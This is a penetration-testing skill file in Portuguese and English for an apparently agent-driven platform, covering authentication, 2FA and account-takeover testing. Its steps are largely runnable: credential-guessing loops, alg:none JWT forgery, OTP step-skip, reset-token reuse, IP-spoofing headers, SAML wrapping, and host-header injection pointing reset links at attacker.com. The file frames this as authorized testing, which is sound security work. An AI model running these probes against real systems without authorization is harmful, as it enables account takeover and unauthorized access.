---
skill_id: skill.family.auth_bypass
name: Auth / 2FA Bypass
version: 1.1.0
category: vulnerability_testing
family_id: auth_bypass
phase_ids:
- P14
- P16
- P19
status: approved
supported_target_types:
- url
- subdomain
- domain
risk_level: medium
noise_level: medium
requires_authorization: true
required_tools:
- nuclei-auth-bypass
optional_tools:
- jwt_tool
- nuclei-jwt
- nuclei-auth
- weak_secret_probe
fallback_tools:
- jwt_tool
- nuclei-jwt
evidence_required:
- request_response_pair
- validation_signal
exit_criteria:
  minimum_tools_attempted: 1
  minimum_evidence_items: 1
  validator_required: true
retry_policy:
  max_attempts: 2
  change_payload_on_retry: true
attack_chain_opportunities: []
allowed_execution_modes:
- safe_validation
- controlled_pentest
safety_rules:
  destructive_payloads_allowed: false
  scope_guard_required: true
legacy_skill_ids:
- skill.vuln.auth_bypass
- skill.vuln.account_takeover
aliases:
- auth bypass
- 2fa bypass
- mfa bypass
- otp bypass
- authentication bypass
- broken authentication
- default credentials
- response manipulation
- account takeover
source_report_ids: []
changelog:
- version: 1.0.0
  date: '2026-11-24'
  change: Unificação na família canônica auth_bypass (skill.family.*), derivada de test_families.py
  requires_human_review: false
---
# Objective

Auth / 2FA Bypass — Acesso a área protegida sem credencial válida ou com credencial padrão.

Família canônica `auth_bypass` (registro: `backend/app/services/test_families.py`).
IDs legados que creditam esta família: `skill.vuln.auth_bypass`, `skill.vuln.account_takeover`.

# When To Use

- Fase(s) primária(s): P14
- Fases relacionadas: P14, P16, P19
- Gatilhos/aliases: auth bypass, 2fa bypass, mfa bypass, otp bypass, authentication bypass, broken authentication, default credentials, response manipulation

# Preconditions

- Superfície correspondente descoberta nas fases de recon (P01–P09)
- Autorização de teste ativo conforme `safety_rules`
- Ferramentas da família disponíveis no runner: `nuclei-auth-bypass`

# Execution Strategy

1. response manipulation: trocar 401→200 no cliente não prova nada; testar acesso server-side direto
2. 2FA: reuso de OTP, ausência de rate limit no verify, bypass via lembrar-dispositivo
3. default creds: somente dicionário mínimo documentado, com autorização

# Tool Mapping

| Tool | Purpose | When |
|------|---------|------|
| nuclei-auth-bypass | templates de bypass | stage 1 |
| weak_secret_probe | segredo fraco forjável (header custom) | stage 2 |

# Payload Candidates

- Ver técnicas manuais acima; probes ativos usam payloads do pack operacional.

# Expected Evidence

| Evidence Type | Description | Required |
|--------------|-------------|---------|
- strong: recurso protegido acessado sem sessão válida
- strong: OTP inválido aceito
- weak: página de login sem rate limit (isso é rate_limiting, não bypass)

Política de evidência: auth_bypass: exige acesso real a recurso protegido; sem isso = candidate

# Validation Logic

- **Sinal de confirmação**: Acesso a área protegida sem credencial válida ou com credencial padrão.
- **Método seguro**: Confirmar bypass/credencial fraca — sem persistir acesso nem brute massivo.
- **Ferramentas de confirmação**: `nuclei-auth-bypass`, `nuclei-auth`

Status: `validated` somente com o sinal forte; evidência fraca = `candidate`;
ausência de superfície = `not_applicable` (nunca silêncio).

# Retry Strategy

- Tentativa 1: ferramenta primária da família
- Tentativa 2: fallback com encoding/payload alternativo (ver pack operacional)

# Post-Execution Updates

```json
{
  "cross_phase_memory.auth_bypass": ["<achados da família>"],
  "phase_ledger.<fase>.status": "completed|partial|blocked",
  "family": "auth_bypass"
}
```

# Changelog

### 1.1.0
- Consolidado o conteúdo detalhado das skills legadas (skill.vuln.auth_bypass, skill.vuln.account_takeover) nesta família.

### 1.0.0
- Source: unificação de nomenclatura (skill.family.*) — registro canônico de famílias
- Approved by: platform
- Approved at: 2026-11-24T00:00:00Z

## Técnicas Detalhadas (Consolidado das Skills Legadas)

### skill.vuln.auth_bypass — Authentication and Authorization Bypass Testing

> Fonte: `skills/vulnerability_testing/auth_bypass.md` (superseded_by skill.family.auth_bypass)

### Objective

Test authentication mechanisms for bypass vulnerabilities and access control for authorization flaws. Cover: default credentials, JWT weaknesses, 2FA bypass, password reset token flaws, OAuth misconfiguration, broken access control, session management issues. Confirm access using minimal, non-destructive probes — do NOT modify, delete, or exfiltrate data.

### When To Use

Select this skill when:
- Admin panels discovered in P03 (endpoint discovery)
- Login forms exist on discovered endpoints
- Active hypotheses include `admin_panel_no_auth`, `default_credentials_candidate`, `jwt_weakness_candidate`, `2fa_bypass_candidate`, `password_reset_flaw`
- Phase P14 is the current `current_pentest_phase_id`
- Database credentials found in P12 (SQLi) need verification
- Reports mention OTP bypass, auth flow confusion, login/logout race

### Preconditions

- Authenticated and unauthenticated endpoint inventory from P03
- Authorization explicitly includes authentication testing
- Human review REQUIRED before running brute-force or credential testing
- Test accounts available for 2FA bypass and session tests

### Offensive Reasoning

Authentication is the last line of defense before full access. A pentester thinks:

- "Is this admin panel using default credentials (`admin:admin`, `admin:password`, `root:root`)?"
- "Is the JWT signed with `HS256` and a weak secret? I can forge tokens."
- "Is there an `alg: none` JWT vulnerability? I can bypass signature verification entirely."
- "Does changing `role: user` to `role: admin` in the JWT payload escalate privileges?"
- "Can I skip the OTP/2FA step by hitting the post-auth endpoint directly after step 1?"
- "Does the password reset token expire? Can I reuse it? Is it sequential?"
- "Is there a `X-Forwarded-For: 127.0.0.1` bypass for IP-restricted admin access?"
- "Are Spring Actuator endpoints (`/actuator/env`, `/actuator/heapdump`) publicly exposed?"
- "Does changing the `email` during password reset let me take over another account?"

Priority bypass vectors (from HackerOne TOPAUTH):
1. Default/weak credentials on login forms and admin panels
2. JWT `alg: none` or weak HS256 secret
3. 2FA/OTP step skip (hit post-auth endpoint after step 1 only)
4. Password reset token: no expiry, brute-forceable, host-header poisoning
5. IP bypass headers (`X-Forwarded-For`, `X-Real-IP`, `X-Original-IP`)
6. Spring Actuator endpoints without authentication
7. HTTP method override (`X-HTTP-Method-Override: DELETE`)
8. OAuth `state` parameter missing/predictable → CSRF on auth
9. Session fixation (set session ID before login, check if preserved)

### Execution Strategy

**HOW to test each bypass vector:**

#### 1. Default Credentials
```bash
### Test top defaults against login endpoint
for cred in "admin:admin" "admin:password" "admin:123456" "root:root" "test:test"; do
  user=$(echo $cred | cut -d: -f1)
  pass=$(echo $cred | cut -d: -f2)
  status=$(curl -s -o /dev/null -w "%{http_code}" -X POST https://target.com/login \
    -d "username=$user&password=$pass" \
    -c /tmp/cookies.txt -L)
  echo "$cred -> $status"
done
```

#### 2. JWT Analysis
```bash
### Step 1: Decode JWT (base64 decode header + payload)
echo "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoiYWRtaW4ifQ" \
  | cut -d. -f1,2 | tr '.' '\n' | while read part; do
    echo "$part" | base64 -d 2>/dev/null && echo
  done

### Step 2: Test alg:none — forge token without signature
### Reconstruct: base64url({"alg":"none","typ":"JWT"}) + "." + base64url(payload) + "."
HEADER=$(echo -n '{"alg":"none","typ":"JWT"}' | base64 | tr '+/' '-_' | tr -d '=')
PAYLOAD=$(echo -n '{"user":"admin","role":"admin"}' | base64 | tr '+/' '-_' | tr -d '=')
FORGED_TOKEN="${HEADER}.${PAYLOAD}."

curl -s "https://target.com/api/admin" \
  -H "Authorization: Bearer $FORGED_TOKEN" \
  -w "\n--- STATUS: %{http_code} ---\n"

### Step 3: Weak secret brute-force (HS256) — hashcat or jwt_tool
### jwt_tool TOKEN -C -d /usr/share/seclists/Passwords/Common-Credentials/best1050.txt
```

#### 3. 2FA / OTP Bypass
```bash
### Step 1: Complete password authentication (step 1)
curl -s -X POST https://target.com/auth/login \
  -d '{"email":"testuser@test.com","password":"password123"}' \
  -H "Content-Type: application/json" \
  -c /tmp/step1_cookie.txt \
  | tee step1_response.txt

### Step 2: SKIP OTP step — try accessing authenticated resource directly
curl -s "https://target.com/api/dashboard" \
  -b /tmp/step1_cookie.txt \
  -w "\n--- STATUS: %{http_code} ---\n" \
  | tee step2_bypass_attempt.txt

### If status 200 and authenticated content returned: 2FA bypass confirmed
### Expected: 302 redirect to /auth/otp or 401 if properly enforced
```

#### 4. Password Reset Token Analysis
```bash
### Step 1: Request reset for test account
curl -s -X POST https://target.com/auth/forgot-password \
  -d '{"email":"testaccount@yourdomain.com"}' \
  -H "Content-Type: application/json"

### Check: 
### - Does the reset link use a short/predictable token?
### - Is the token numeric (can be brute-forced)?
### - Does the token expire after use?
### - Rate limiting on /auth/reset-password?

### Step 2: Test token reuse — use the same token twice
curl -s -X POST https://target.com/auth/reset-password \
  -d '{"token":"VALID_TOKEN","password":"NewPass123!"}' \
  -H "Content-Type: application/json" \
  | tee first_use.txt

curl -s -X POST https://target.com/auth/reset-password \
  -d '{"token":"VALID_TOKEN","password":"AnotherPass456!"}' \
  -H "Content-Type: application/json" \
  | tee second_use.txt
### If second use succeeds: token not invalidated after use
```

#### 5. IP Bypass Headers
```bash
### Test IP restriction bypass on admin endpoint
for header in "X-Forwarded-For" "X-Real-IP" "X-Originating-IP" "X-Remote-IP" "X-Client-IP"; do
  status=$(curl -s -o /dev/null -w "%{http_code}" "https://target.com/admin" \
    -H "$header: 127.0.0.1")
  echo "$header: 127.0.0.1 -> $status"
done
```

#### 6. Spring Actuator Exposure
```bash
### Check common actuator endpoints
for ep in "actuator" "actuator/env" "actuator/health" "actuator/info" \
          "actuator/heapdump" "actuator/mappings" "actuator/beans"; do
  status=$(curl -s -o /dev/null -w "%{http_code}" "https://target.com/$ep")
  echo "/$ep -> $status"
done
```

### Tool Mapping

| Tool | Purpose | When |
|------|---------|------|
| ffuf | HTTP request fuzzing for bypass headers/params | Always first |
| hydra | Credential brute-force (REQUIRES explicit auth) | Only if brute-force authorized |
| curl | Manual bypass verification | Confirm findings |
| wapiti | Passive auth misconfiguration scanner | Supplementary |

### Payload Candidates

Default credentials (top 20):
```
admin:admin, admin:password, admin:123456, admin:admin123
root:root, root:password, root:toor
test:test, guest:guest, demo:demo
administrator:administrator, admin:
operator:operator, support:support
```

JWT bypass payloads:
```json
{"alg": "none"}
{"alg": "HS256"}
{"alg": "RS256", "kid": "../../dev/null"}
```

IP bypass headers:
```
X-Forwarded-For: 127.0.0.1
X-Real-IP: 127.0.0.1
X-Originating-IP: 127.0.0.1
X-Remote-IP: 127.0.0.1
X-Client-IP: 127.0.0.1
```

HTTP method override:
```
X-HTTP-Method-Override: DELETE
X-HTTP-Method: PUT
_method=DELETE (form field)
```

Password reset token patterns to check:
- Token is numeric and short (4–6 digits): brute-forceable
- Token appears in sequential pattern across accounts
- Token in URL leaks via Referer header to external analytics

### MCP Execution Requirements

```json
{
  "mcp_request_id": "mcp_P14_ffuf_auth",
  "phase_id": "P14",
  "skill_id": "skill.vuln.auth_bypass",
  "tool_name": "ffuf",
  "profile": "ffuf_post_form",
  "target": "{{login_endpoint_url}}",
  "arguments": {
    "wordlist": "/usr/share/seclists/Passwords/Default-Credentials/default-passwords.txt",
    "method": "POST",
    "data": "username=USERW&password=PASSW",
    "match_codes": "200,302",
    "filter_size": "{{baseline_response_size}}",
    "timeout": 10
  },
  "expected_evidence": ["bypass_confirmed", "authentication_mechanism_identified"]
}
```

### Expected Evidence

| Evidence Type | Description | Required | HOW to collect |
|--------------|-------------|---------|----------------|
| `bypass_confirmed` | HTTP response showing authenticated access | Yes | curl response with 200 + dashboard/admin content |
| `authentication_mechanism_identified` | Auth type: form/JWT/OAuth/basic/digest | Yes | Headers analysis, login form inspection |
| `access_control_finding` | IDOR/privilege escalation finding with proof | Yes (if found) | Cross-user request comparison |
| `default_credentials_found` | Username:password pair that worked | If found | ffuf/hydra output showing successful login |
| `jwt_weakness` | JWT algorithm + weakness type (alg:none/weak-secret) | If found | Decoded JWT + forged token + successful response |
| `bypass_technique` | Header/parameter/method that bypassed auth | If found | curl command + response showing access |
| `2fa_bypass_proof` | Step-1 session accessing post-auth endpoint | If found | curl with step1 cookie showing dashboard access |
| `password_reset_flaw` | Token reuse, no expiry, or brute-forceable token | If found | Two reset attempts with same token |

**HOW to confirm bypass (not just HTTP 200):**
- Check response body: contains `"user":`, `"email":`, dashboard content, admin panel elements.
- NOT a bypass: HTTP 200 on a public page, a login redirect (302), or a "wrong credentials" response.
- For JWT: successful 200 on a protected endpoint using the forged/alg-none token.

### Validation Logic

**HOW to validate — step by step:**

1. **Identify the auth mechanism**: Form-based, JWT, OAuth, Basic, API key. Check login endpoint, `Authorization` header format, cookies.
2. **Choose the bypass to test**: Default creds, JWT alg:none, 2FA skip, IP header, password reset.
3. **Establish baseline (failed auth)**: Send an intentionally wrong credential and record the response (size, status, body).
4. **Send the bypass**: Execute the specific technique.
5. **Compare response**: Bypass confirmed when: response body contains authenticated user data OR response redirects to authenticated area (not login page).
6. **Verify access scope**: Access a protected resource (e.g., `/api/profile`, `/admin/users`) to confirm the bypass grants real access.

Status decisions:
- `validated`: Protected endpoint returns 200 with authenticated content using the bypass technique. Requires content confirmation, not just status code.
- `partial`: Bypass technique returns different response (different error, different size) but no confirmed access to authenticated content.
- `inconclusive`: All techniques return same failed auth response; auth is correctly enforced.
- `blocked`: Brute-force not authorized, no test accounts, scope excludes auth testing.

**FALSE POSITIVE**: HTTP 200 on POST to login doesn't mean authentication succeeded — check response body for "logged in", redirect to dashboard, or session cookie set. `{"success": false}` with 200 is NOT a bypass.

### Retry Strategy

Attempt 1: Default credentials test + JWT analysis + IP bypass headers

Attempt 2 (no hits):
- Try HTTP method override (`X-HTTP-Method-Override`)
- Test password reset flow for token weaknesses
- Test session fixation (set session ID before login, check if preserved after)
- Check Spring Actuator endpoints
- Log: "default_creds_failed, jwt_valid, trying_session_management"

#### reddelexc Techniques (2.1.0)

##### OTP Logic Flaw — Login as Any User (Snapchat pattern)
```
1. User A calls /otp/logout (invalidates session)
2. User A calls /otp/login with User B's phone number
3. OTP is sent to User B's phone but server authenticates User A's session
→ Login as User B without their credentials
```
Look for race window between OTP request and session binding.

##### Empty Field Bypass (Ubiquiti pattern)
```bash
curl -X POST https://target.com/api/login   -d '{"username": "", "password": ""}'
### OR
curl -X POST https://target.com/api/login   -d '{"username": "admin", "password": null}'
```
When the server skips validation for empty/null fields and grants access.

##### Response Manipulation to Skip Registration/Login
1. Intercept the login response where MFA is required.
2. Change the `"mfa_required": true` field to `false` (or `"success": false` to `true`).
3. Confirm server honours the manipulated client-side state.
Signals: single-page apps with client-side routing based on API response status.

##### SAML Authentication Bypass → SSO
SAML response is XML signed, but the signature may only cover the Assertion, not the whole response:
```xml
<!-- Wrap signed Assertion inside unsigned Response wrapper -->
<samlp:Response>
  <samlp:Response><!-- Original valid signed response --></samlp:Response>
  <saml:Assertion><!-- Injected unsigned assertion --></saml:Assertion>
</samlp:Response>
```
Tool: `saml-raider` (Burp extension).

##### Docker Registry Without Authentication → Image Dump
```bash
### Check if registry has auth
curl -sS https://registry.target.com/v2/_catalog
### If 200 without auth: pull images and inspect for credentials
docker pull registry.target.com/production-app:latest
docker inspect registry.target.com/production-app:latest | grep -i env
```

#### codebygk Techniques (3.0.0)

##### Mass Account Takeover via Alternate Path (TaxJar — $13,000)
When password reset or SSO token uses a predictable or shared mechanism:
```bash
### Pattern: alternate authentication path bypasses MFA or session binding
### TaxJar: mass ATO without user interaction via alternate auth channel
### Step 1: identify alternate login paths (SSO, magic link, API token auth)
curl -s "https://target.com/api/v1/auth/sso" -d "email=victim@example.com"
### Step 2: check if alternate path skips primary auth factor
### Step 3: if magic link or token is predictable, test token entropy
python3 -c "import secrets; print(secrets.token_hex(4))"  # 4 bytes = predictable
### Evidence: same token works across accounts or has low entropy
```

##### TikTok Account Recovery Bypass ($12,000)
Account recovery flows often have weaker auth than primary login:
```bash
### Target: "forgot password" / "account recovery" endpoints
### Pattern: recovery OTP length or entropy is weaker than login OTP
### Test: request recovery for own account, observe OTP format
curl -s -X POST "https://target.com/account/recover" \
  -d "phone=+15551234567" -v 2>&1 | grep -i "otp\|token\|code"
### If OTP is 4-digit numeric (10,000 combos) without rate limit → brute forceable
### Safe test: request own recovery OTP, measure length and test rate limiting
for i in {1..5}; do
  curl -s -X POST "https://target.com/account/recover/verify" \
    -d "code=000$i" -w " HTTP:%{http_code}
"
done
### If no lockout after 5 attempts → rate limiting missing on recovery path
```

##### OAuth Email Verification Bypass ($3,000)
OAuth flow skips email verification if "email_verified=true" can be forged:
```bash
### Step 1: Register with email X via OAuth provider (Google/GitHub)
### Step 2: Find if the app trusts email_verified claim from OAuth token
### Step 3: Craft OAuth token with email_verified=true for unverified email
### JWT manipulation: change email_verified from false to true
python3 -c "
import base64, json
### Decode JWT payload (no signature verification bypass needed here)
token = 'eyJ...'  # captured OAuth token
payload = token.split('.')[1] + '=='
decoded = json.loads(base64.b64decode(payload))
print(decoded)
### If email_verified is in payload and app trusts it without server validation
### → submit with modified claim
"
```

### Chaining Opportunities

| Signal | Creates Hypothesis | Feeds Skill |
|--------|-------------------|------------|
| Admin access confirmed | `full_admin_compromise` | `attack_chains/exposed_git_to_credential_leak.md` |
| JWT `alg: none` confirmed | `jwt_forgery_full_takeover` | `vulnerability_testing/jwt_oauth.md` |
| IDOR confirmed | `horizontal_priv_esc_confirmed` | `vulnerability_testing/idor_object_authorization.md` |
| Default creds on DB admin panel | `db_full_access_confirmed` | `vulnerability_testing/sqli.md` |
| Password reset flaw | `account_takeover_via_reset` | `vulnerability_testing/account_takeover.md` |
| 2FA bypass confirmed | `auth_control_absent` | `vulnerability_testing/account_takeover.md` |
| Spring Actuator heapdump | `credential_exposure_in_heap` | `vulnerability_testing/information_disclosure.md` |

### Post-Execution Updates

```json
{
  "vulnerabilidades_encontradas": ["<Auth bypass finding with technique, endpoint, severity>"],
  "cross_phase_memory.auth_findings": ["<bypassed endpoints>"],
  "active_hypotheses": ["<per chaining signal>"],
  "attack_paths": ["<if admin access or JWT forgery confirmed>"],
  "phase_ledger.P14.status": "completed|partial|blocked",
  "phase_ledger.P14.evidence_ids": ["<evidence_id>"],
  "pentest_phase_index": 14
}
```

#### Changelog

##### 3.0.0
- Source: codebygk/hackerone-bug-bounty-reports
- Change type: technique_enrichment
- Added: Mass ATO via alternate auth path (TaxJar $13k), TikTok account recovery bypass ($12k), OAuth email_verified bypass pattern ($3k).
- Approved by: human_review
- Approved at: 2026-05-25T00:00:00Z

##### 2.1.0
- Source: reddelexc/hackerone-reports
- Change type: technique_enrichment
- Added: OTP logic flaw (Snapchat), empty field bypass (Ubiquiti), response manipulation, SAML wrapping attack, Docker registry without auth from reddelexc TOPAUTH.
- Approved by: human_review
- Approved at: 2026-05-25T00:00:00Z

##### 2.0.0
- Source: hackerone-tops-reports-2026-05-20
- Change type: major_improvement
- Added learning: 2FA step-skip, password reset token reuse/brute-force, Spring Actuator exposure, JWT alg:none with exact forge steps, IP header bypass enumeration, HOW-TO for each technique from TOPAUTH.
- Added: exact curl commands, HOW to confirm bypass vs false positive, step-by-step validation logic.
- Approved by: human_review
- Approved at: 2026-05-20T00:00:00Z

### skill.vuln.account_takeover — Account Takeover Risk Assessment

> Fonte: `skills/vulnerability_testing/account_takeover.md` (superseded_by skill.family.auth_bypass)

### Objective

Assess account takeover risk in authentication, password reset, email change, token and session workflows using only authorized test accounts. An Account Takeover (ATO) finding requires demonstrating that an attacker can gain control of another user's account without knowing their credentials.

### When To Use

Use when reports or memory mention:
- Password reset link/token manipulation
- Email change without verification
- OAuth token leakage or missing state parameter
- Session token fixation or persistence after logout
- HTTP Request Smuggling leading to session theft
- XSS on sensitive pages (stored XSS in admin → session steal)
- CSRF on account settings (email/password change)
- OTP/2FA bypass
- Unverified email change allowing attacker to set their own email
- Zero-click ATO (no victim interaction required)

### Preconditions

- At least two authorized test accounts exist.
- No real user account, credential or token is used.
- State changes are reversible and documented.
- Email testing uses attacker-controlled test email only.

### Offensive Reasoning

- O que essa descoberta pode permitir? Loss of account control — attacker logs in as victim.
- Isso pode gerar pivo? Yes, account control exposes data, payment methods, and business functions.
- Isso pode expor credenciais? It may expose or misuse tokens; collection is blocked beyond test accounts.
- Isso pode aumentar superficie? Yes, it identifies auth workflow boundaries.
- Isso pode virar cadeia de risco? Yes, ATO is often the combined impact of multiple weaker issues.

Common HackerOne ATO patterns (TOPACCOUNTTAKEOVER):
- **Password reset + Host header**: Send reset with `Host: attacker.com` — link goes to attacker's server.
- **Email change without verification**: Change email to attacker-controlled without confirming old email.
- **Reset token no-expiry**: Token from 30 days ago still works.
- **OAuth `state` param missing**: CSRF on OAuth authorization → attacker-linked account.
- **XSS → session theft**: Stored XSS in admin-visible field captures admin session cookie.
- **Session token after logout**: Token remains valid after logout — attacker can reuse it.
- **CSRF on email change**: No CSRF token on `/settings/email` → attacker changes victim's email via CSRF.
- **HTTP Request Smuggling → session prefix injection**: Desync smuggles attacker data into victim's next request.

### Execution Strategy

**Attack chain 1: Password Reset Manipulation**
```bash
### Test 1: Host header injection in password reset
curl -s -X POST https://target.com/auth/forgot-password \
  -H "Host: attacker.com" \
  -d '{"email":"testaccount@yourdomain.com"}' \
  -H "Content-Type: application/json"
### Check: does the reset email link use "attacker.com"?
### Evidence: capture the reset email and check the link's domain

### Test 2: X-Forwarded-Host injection
curl -s -X POST https://target.com/auth/forgot-password \
  -H "X-Forwarded-Host: attacker.com" \
  -d '{"email":"testaccount@yourdomain.com"}' \
  -H "Content-Type: application/json"

### Test 3: Token reuse after use
curl -s -X POST https://target.com/auth/reset-password \
  -d '{"token":"RESET_TOKEN","password":"NewPass1!"}' && \
curl -s -X POST https://target.com/auth/reset-password \
  -d '{"token":"RESET_TOKEN","password":"NewPass2!"}' \
  | grep -i "success\|error\|invalid"
### If second attempt succeeds: token not invalidated

### Test 4: Token not expired (request token, wait 24h in test; or check if old token still works)
```

**Attack chain 2: Email Change Without Verification**
```bash
### Step 1: Change email to attacker-controlled email (no confirmation required)
curl -s -X PUT https://target.com/api/account/email \
  -H "Authorization: Bearer TEST_ACCOUNT_TOKEN" \
  -d '{"email":"attacker@attacker.com"}' \
  -H "Content-Type: application/json" \
  | tee email_change_response.txt

### Step 2: Check if confirmation was sent to OLD email
### If email changed without confirming old address ownership: ATO vector

### Step 3: Try password reset on new email
curl -s -X POST https://target.com/auth/forgot-password \
  -d '{"email":"attacker@attacker.com"}' \
  -H "Content-Type: application/json"
### If reset link goes to attacker email: ATO confirmed
```

**Attack chain 3: OAuth Missing State Parameter**
```bash
### Step 1: Capture the OAuth authorization URL
### e.g., https://target.com/oauth/authorize?client_id=X&redirect_uri=Y&state=RANDOM

### Step 2: Check if 'state' parameter is validated
curl -s "https://target.com/oauth/callback?code=AUTH_CODE&state=ATTACKER_CONTROLLED_VALUE" \
  | grep -i "error\|success\|token"
### If state is not validated: OAuth CSRF → ATO
```

**Attack chain 4: Session Token After Logout**
```bash
### Step 1: Capture active session token
TOKEN=$(curl -s -X POST https://target.com/auth/login \
  -d '{"email":"test@test.com","password":"pass"}' \
  -H "Content-Type: application/json" \
  | jq -r '.token')

### Step 2: Logout
curl -s -X POST https://target.com/auth/logout \
  -H "Authorization: Bearer $TOKEN"

### Step 3: Test if token still works after logout
curl -s "https://target.com/api/profile" \
  -H "Authorization: Bearer $TOKEN" \
  -w "\n--- STATUS: %{http_code} ---\n"
### If 200: session not invalidated on server side
```

### Tool Mapping

- curl: workflow request comparison.
- curl-headers: session/cookie/token control capture.
- manual_review: severity and precondition review.
- manual_http_probe: browser-only auth flows (OAuth, SSO).

### Payload Candidates

- Host header: `Host: attacker.com` or `X-Forwarded-Host: attacker.com` on password reset.
- Email change: attacker-controlled email without old-email verification.
- OAuth state: `state=FIXED_VALUE` across requests to check if server validates.
- Session token: replayed after logout.
- Cross-account token: Account B's session replayed on Account A's endpoint.

### MCP Execution Requirements

Compile a Tool Plan for `curl` via MCP. Evidence must include workflow step, account role, token/control state and negative control. Never use real email addresses or real user sessions.

### Expected Evidence

For each ATO technique tested:

- `workflow_steps`: numbered sequence of the attack chain (e.g., "1. Request reset, 2. Capture token, 3. Submit reset with modified host header").
- `token_or_reset_control_state`: the value being tested (token, session cookie, email, state param) and whether server validated it.
- `attacker_account_used`: which test account was used as the "attacker" role.
- `victim_account_used`: which test account was used as the "victim" role.
- `negative_control`: expected failure case — e.g., confirmed old-session fails after proper logout.
- `impact_context`: what account capability would be gained by the attacker.
- `ato_chain_steps`: full curl command sequence showing the attack from start to finish.

**HOW to confirm ATO is valid:**
- Password reset with modified Host: check the email received by test account — does the link domain match attacker's host?
- Email change: verify the change happened server-side via GET /api/profile after the change.
- OAuth state: confirm the attacker can link their account OR receive the victim's auth code.
- Session after logout: GET /api/profile returns 200 with victim's data using post-logout token.

### Validation Logic

**HOW to validate — step by step:**

1. **Establish victim's account state baseline**: GET /api/profile as victim → record email, role, data.
2. **Execute the ATO technique** with the attacker account or manipulated flow.
3. **Verify server-side impact**: Does the attacker gain access to victim's data? Does victim's account state change?
4. **Run negative control**: Confirm that a correctly implemented check would block the attack (e.g., logout properly invalidates token).
5. **Document the minimum viable attack chain**: How many steps? Does it require victim interaction?

Status decisions:
- `validated`: Attacker gains authenticated access to victim's account OR victim's account settings changed without victim action, confirmed via server-side GET. Zero-click variants are critical.
- `partial`: Attack chain partially works (e.g., reset token captured but not redeemable due to other control) OR requires victim interaction that was not simulated.
- `inconclusive`: All ATO vectors blocked by server-side controls.
- `blocked`: Test requires real user email interaction, non-test accounts, or actions outside authorized scope.

### Retry Strategy

Retry with a fresh test token or session. Do not brute force OTPs, passwords or reset tokens.

On retry:
- Try with different email format (dots, subaddressing: `test+tag@domain.com`).
- Try with different OAuth flow variants (implicit vs code flow).
- Try combining two weaker vectors (e.g., open redirect + reset token leakage).

### Chaining Opportunities

- ATO via password reset Host injection → full account control.
- ATO via email change without verification → passwordless login.
- ATO via expired/reusable token → account persistence.
- ATO via XSS session theft → admin account compromise.
- ATO via OAuth CSRF → account linking to attacker identity.

### False Positive Controls

- Verify server-side account state change via GET endpoint.
- Compare owner and non-owner behavior with clear role separation.
- Confirm tokens expire or cannot be reused as expected.
- Ensure password reset email link was received at test email (not guessed).

### Post-Execution Updates

Update account-risk hypotheses, evidence strength, human review queue and report severity.

#### Changelog

##### 2.0.0
- Source: hackerone-tops-reports-2026-05-20
- Change type: major_improvement
- Added learning: Host header injection in password reset, email change without verification, OAuth missing state, session token after logout, XSS→ATO chain patterns from TOPACCOUNTTAKEOVER.
- Added: exact curl commands for each ATO chain, HOW to confirm each vector, zero-click vs user-interaction distinction.
- Approved by: human_review
- Approved at: 2026-05-20T00:00:00Z

##### 1.0.0
- Source: reddelexc-hackerone-toplists-2026-05-20
- Change type: initial_skill
- Approved by: human_review
- Approved at: 2026-05-20T00:00:00Z
